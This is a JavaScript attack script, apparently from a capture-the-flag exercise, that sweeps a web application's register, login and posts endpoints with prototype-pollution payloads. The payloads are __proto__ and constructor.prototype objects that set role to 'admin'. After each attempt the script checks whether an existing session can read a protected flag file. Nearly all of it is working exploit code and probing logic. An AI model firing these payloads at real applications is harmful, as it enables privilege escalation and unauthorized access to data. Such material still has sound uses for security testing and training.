import { req } from './cli.mjs';

const P = '/cos/blog-assets-1250000000/flag-part2.txt';
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, ''])[1] || t.replace(/\s+/g, ' ').slice(0, 80);
const rnd = () => 'p' + Math.random().toString(36).slice(2, 9);
const post = (path, rawBody) => req(path, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: rawBody });

async function after(label, rawBody, path = '/api/register') {
  const r = await post(path, rawBody);
  const sid = (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
  let me = { status: '-', text: '-' }, cos = { status: '-', text: '' };
  if (sid) { me = await req('/api/me', { sid }); cos = await req(P, { sid }); }
  console.log(String(r.status).padEnd(4), label.padEnd(56), '|', r.text.slice(0, 46).padEnd(48), '| me:', me.status, me.text.slice(0, 56).padEnd(58), '| cos:', cos.status, code(cos.text));
  return { r, sid, me, cos };
}

console.log('=== baseline: fresh account -> is role guest? ===');
const U0 = rnd(), PW = 'Passw0rd!';
const base = await after('fresh register ' + U0, JSON.stringify({ username: U0, password: PW }));
const baseSid = base.sid;

console.log('\n=== A. pollution shapes on REGISTER ===');
const shapes = [
  ['direct __proto__ role', { username: rnd(), password: PW, __proto__: { role: 'admin' } }],
  ['nested a.__proto__', { username: rnd(), password: PW, a: { __proto__: { role: 'admin' } } }],
  ['nested a.b.__proto__', { username: rnd(), password: PW, a: { b: { __proto__: { role: 'admin' } } } }],
  ['constructor.prototype', { username: rnd(), password: PW, constructor: { prototype: { role: 'admin' } } }],
  ['a.constructor.prototype', { username: rnd(), password: PW, a: { constructor: { prototype: { role: 'admin' } } } }],
];
for (const [n, o] of shapes) {
  await after(n, JSON.stringify(o));
  const m = await req('/api/me', { sid: baseSid });
  console.log('        -> pre-existing session role now:', m.text.slice(0, 70));
  const c = await req(P, { sid: baseSid });
  console.log('        -> pre-existing session cos:', c.status);
}

console.log('\n=== B. pollution shapes on LOGIN (merge into session) ===');
for (const [n, o] of [
  ['login + __proto__ role', { username: U0, password: PW, __proto__: { role: 'admin' } }],
  ['login + nested a.__proto__', { username: U0, password: PW, a: { __proto__: { role: 'admin' } } }],
  ['login + constructor.prototype', { username: U0, password: PW, constructor: { prototype: { role: 'admin' } } }],
  ['login + a.constructor.prototype', { username: U0, password: PW, a: { constructor: { prototype: { role: 'admin' } } } }],
]) await after(n, JSON.stringify(o), '/api/login');

console.log('\n=== C. pollution via /api/posts body (if it merges anything) ===');
for (const [n, o] of [
  ['posts + __proto__', { __proto__: { role: 'admin' } }],
  ['posts + a.__proto__', { a: { __proto__: { role: 'admin' } } }],
]) {
  const r = await req('/api/posts?page_id=MQ==', { sid: baseSid, method: 'POST', body: o });
  console.log('  ', n.padEnd(24), r.status, r.text.slice(0, 60));
}

console.log('\n=== D. final state of pre-existing session ===');
console.log('  me :', (await req('/api/me', { sid: baseSid })).text);
console.log('  cos:', code((await req(P, { sid: baseSid })).text));

console.log('\n=== E. does __proto__ with primitives still 400? ===');
for (const b of ['{"username":"' + rnd() + '","password":"' + PW + '","__proto__":"x"}',
  '{"username":"' + rnd() + '","password":"' + PW + '","__proto__":null}',
  '{"username":"' + rnd() + '","password":"' + PW + '","__proto__":1}',
  '{"username":"' + rnd() + '","password":"' + PW + '","constructor":1}',
  '{"username":"' + rnd() + '","password":"' + PW + '","constructor":"x"}'])
  await after(b.slice(0, 55), b);
